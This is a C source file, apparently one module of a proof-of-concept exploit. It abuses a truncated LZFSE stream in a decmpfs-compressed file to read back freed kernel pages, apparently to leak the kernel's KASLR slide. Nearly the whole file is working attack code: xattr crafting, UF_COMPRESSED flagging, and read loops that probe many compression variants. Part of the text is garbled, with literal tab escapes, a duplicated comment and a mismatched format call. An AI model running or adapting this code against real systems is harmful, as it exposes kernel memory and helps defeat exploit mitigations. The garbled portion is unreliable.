/* leak.c: libcompression: an LZFSE stream that ends inside a "bvxn" block is
 * reported as fully decoded, so a compressed file reads back as the freed
 * pages decmpfs decompressed into.
 *
 * compression_decode_buffer(COMPRESSION_LZFSE) returns the whole destination
 * size when an LZVN block's payload is cut short, having written almost none
 * of it. A UF_COMPRESSED file whose com.apple.decmpfs holds such a stream
 * therefore reads back 65536 bytes of which only the first few are the file's
 * own plaintext. The rest is what the pages AppleFSCompressionTypeZlib.kext
 * decompressed into held when the VM free list handed them over.
 *
 *   [1] Compress 698 bytes with LZFSE (one "bvxn" block) and drop the last 22.
 *   [2] Create the file, set com.apple.decmpfs (type 11, uncompressed_size
 *       65536, the stream inline) and UF_COMPRESSED, and map it shared.
 *   [3] msync(MS_INVALIDATE), then read(2) the file.
 */
#define _DARWIN_C_SOURCE
#include <compression.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <unistd.h>

#include "leak.h"
#include "kaslr_log.h"

#define printf(...) kslide_logf(0, __VA_ARGS__)
#define fprintf(stream, ...) kslide_logf((stream) == stderr, __VA_ARGS__)
#define perror(label) kslide_log_perror(label)

#define SIZE    65536u  /* uncompressed_size */
#define PLAIN   698u    /* bytes the "bvxn" block really holds */
#define CUT     22u     /* bytes dropped from the end of the stream */
#define MAXMISS 64      /* consecutive failed reads that mean it is fixed */

const char *leak_usage = "<writable dir>";
const char *leak_unit = "read";
int leak_step = 3;
size_t leak_cap = SIZE;

/* buf[0] is file offset 0. read(2) copies out of the file's page cache, and
 * decmpfs decompressed into those 16 KiB pages straight off the VM free list;
 * file offset 0 is the first byte of the first of them. So buf[0] sits at
 * offset 0 in its kernel page, and the 65536 bytes cut back into four whole
 * pages. */
size_t leak_kpage_off = 0;

static unsigned char plain[PLAIN];
static char path[1024];
static int fd = -1;
static void *map = MAP_FAILED;
static int miss;
static char lastErr[128] = "no read attempted";

const char *leak_last_error(void)
{
	return lastErr;
}

int leak_setup(int argc, char **argv)
{
	unsigned char stream[PLAIN + 256];
	unsigned char x[16 + sizeof stream];
	uint32_t magic = 0x636d7066, type = 11;  /* 'fpmc', LZFSE in the xattr */
	uint64_t usize = SIZE;
	size_t slen;

	if (argc < 1) {
		fprintf(stderr, "need %s\n", leak_usage);
		return 2;
	}

	/* [1] */
	for (unsigned i = 0; i < PLAIN; i++)
		plain[i] = (unsigned char)(0x80 + i % 26);
	slen = compression_encode_buffer(stream, sizeof stream, plain, PLAIN, NULL,
	    COMPRESSION_LZFSE);
	if (slen <= CUT + 12 || memcmp(stream, "bvxn", 4) != 0) {
		fprintf(stderr, "encoder did not produce a single LZVN block (len %zu)\n",
			slen);
		return 2;
	}
	slen -= CUT;
	printf("[1] LZFSE stream: one \"bvxn\" block for %u bytes, last %u bytes "
	       "dropped -> %zu bytes\n", PLAIN, CUT, slen);

	/* [2] */
	memcpy(x, &magic, 4);
	memcpy(x + 4, &type, 4);
	memcpy(x + 8, &usize, 8);
	memcpy(x + 16, stream, slen);

	/* 27.4 beta: the kernel reports an empty compressed file as 0 bytes,
	 * so the read never reaches the decompressed pages. Probe variants:
	 * empty vs. the plaintext written in, several cut lengths, and the
	 * uncut stream. Keep the first whose read spans the whole uncompressed
	 * buffer; every result is recorded so a total failure still says what
	 * each variant did. */
	/* Pair each decmpfs type with every libcompression algorithm, encode
	 * a valid 698-byte stream, and check decode (usize = 698). Types that
	 * decode are then probed with the original trick: an over-reported
	 * uncompressed_size (65536) with the stream cut short. */
\t/* Pair each decmpfs type with every libcompression algorithm, encode
\t * a valid 698-byte stream, and check decode (usize = 698). Types that
\t * decode are then probed with the original trick: an over-reported
\t * uncompressed_size (65536) with the stream cut short. */
\tstruct typealg { unsigned type; int alg; };
\tstruct typealg pairs[64];
\tunsigned npairs = 0;
\tconst int algs[] = { COMPRESSION_LZFSE, COMPRESSION_ZLIB,
\t                     COMPRESSION_LZ4, COMPRESSION_LZMA,
\t                     COMPRESSION_LZ4_RAW };
\tfor (unsigned t = 1; t <= 12 && npairs < 64; t++)
\t\tfor (unsigned a = 0; a < sizeof algs / sizeof algs[0]; a++) {
\t\t\tpairs[npairs].type = t;
\t\t\tpairs[npairs].alg = algs[a];
\t\t\tnpairs++;
\t\t}
\tint alive[13] = {0};
\tchar summary[560] = "cal:";
\tfor (unsigned pi = 0; pi < npairs; pi++) {
\t\tunsigned type = pairs[pi].type;
\t\tint alg = pairs[pi].alg;
\t\tslen = compression_encode_buffer(stream, sizeof stream, plain,
\t\t                                 PLAIN, NULL, alg);
\t\tif (slen <= 12)
\t\t\tcontinue;
\t\tmemcpy(x + 4, &type, 4);
\t\tmemcpy(x + 8, &usize, 8);
\t\tmemcpy(x + 16, stream, slen);
\t\tsnprintf(path, sizeof path, "%s/lzfse_short_block.%d.%u",
\t\t         argv[0], getpid(), type);
\t\tfd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
\t\tif (fd < 0) continue;
\t\tif (write(fd, plain, PLAIN) != PLAIN) { close(fd); continue; }
\t\tclose(fd);
\t\tfd = -1;
\t\tif (setxattr(path, "com.apple.decmpfs", x, 16 + slen, 0,
\t\t             XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED))
\t\t\tcontinue;
\t\tfd = open(path, O_RDONLY);
\t\tif (fd < 0) continue;
\t\tmap = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0);
\t\tif (map == MAP_FAILED) { leak_teardown(); continue; }
\t\tunsigned char probe[SIZE];
\t\tmemset(probe, 0, sizeof probe);
\t\tmsync(map, SIZE, MS_INVALIDATE);
\t\tssize_t got = pread(fd, probe, SIZE, 0);
\t\tsnprintf(summary + strlen(summary), sizeof summary - strlen(summary),
\t\t         " t%u.%d:%zd", type, alg, got);
\t\tif (got == (ssize_t)PLAIN) alive[type] = 1;
\t\tleak_teardown();
\t}
\tfor (unsigned pi = 0; pi < npairs; pi++) {
\t\tunsigned type = pairs[pi].type;
\t\tint alg = pairs[pi].alg;
\t\tif (!alive[type]) continue;
\t\tslen = compression_encode_buffer(stream, sizeof stream, plain,
\t\t                                 PLAIN, NULL, alg);
\t\tmemcpy(x + 4, &type, 4);
\t\tmemcpy(x + 16, stream, slen - CUT);
\t\tuint64_t big = SIZE;
\t\tmemcpy(x + 8, &big, 8);
\t\tsnprintf(path, sizeof path, "%s/lzfse_short_block.%d.big",
\t\t         argv[0], getpid(), type);
\t\tfd = open(path, O_CREAT | O_TRUNC | O_RDWR, 0600);
\t\tif (fd < 0) continue;
\t\tclose(fd);
\t\tfd = -1;
\t\tif (setxattr(path, "com.apple.decmpfs", x, 16 + slen - CUT, 0,
\t\t             XATTR_NOFOLLOW) || chflags(path, UF_COMPRESSED))
\t\t\tcontinue;
\t\tfd = open(path, O_RDONLY);
\t\tif (fd < 0) continue;
\t\tmap = mmap(NULL, SIZE, PROT_READ, MAP_SHARED, fd, 0);
\t\tif (map == MAP_FAILED) { leak_teardown(); continue; }
\t\tunsigned char probe[SIZE];
\t\tmemset(probe, 0, sizeof probe);
\t\tmsync(map, SIZE, MS_INVALIDATE);
\t\tssize_t got = pread(fd, probe, SIZE, 0);
\t\tsnprintf(summary + strlen(summary), sizeof summary - strlen(summary),
\t\t         " big%u.%d:%zd", type, alg, got);
\t\tif (got == (ssize_t)SIZE) {
\t\t\tmiss = 0;
\t\t\treturn 0;
\t\t}
\t\tleak_teardown();
\t}
\tsnprintf(lastErr, sizeof lastErr, "no variant spans the buffer:%s",
\t         summary);
\tfprintf(stderr, "%s\\n", lastErr);
\treturn 2;
}

/* [3] */
ssize_t leak_once(unsigned char *buf)
{
	ssize_t got;

	if (map == MAP_FAILED)
		return -2;
	msync(map, SIZE, MS_INVALIDATE);
	got = pread(fd, buf, SIZE, 0);
	if (got <= 0) {
		snprintf(lastErr, sizeof lastErr, "pread %zd: %s (miss %d)",
		         got, strerror(errno), miss + 1);
		if (miss < 3 || miss == MAXMISS)
			fprintf(stderr, "pread %zd: %s (miss %d)\n",
			        got, strerror(errno), miss + 1);
		return ++miss > MAXMISS ? -2 : -1;  /* every read failing: fixed */
	}
	if (miss && miss < 3)
		fprintf(stderr, "pread recovered after %d misses: %zd bytes\n",
		        miss, got);
	miss = 0;
	return got;
}

int leak_expected(const unsigned char *buf, size_t off)
{
	return buf[off] == 0 || (off < PLAIN && buf[off] == plain[off]);
}

/* The app can run again in the same process: reset everything here. */
void leak_teardown(void)
{
	if (map != MAP_FAILED)
		munmap(map, SIZE);
	map = MAP_FAILED;
	if (fd >= 0)
		close(fd);
	fd = -1;
	if (path[0])
		unlink(path);
	path[0] = 0;
	miss = 0;
}

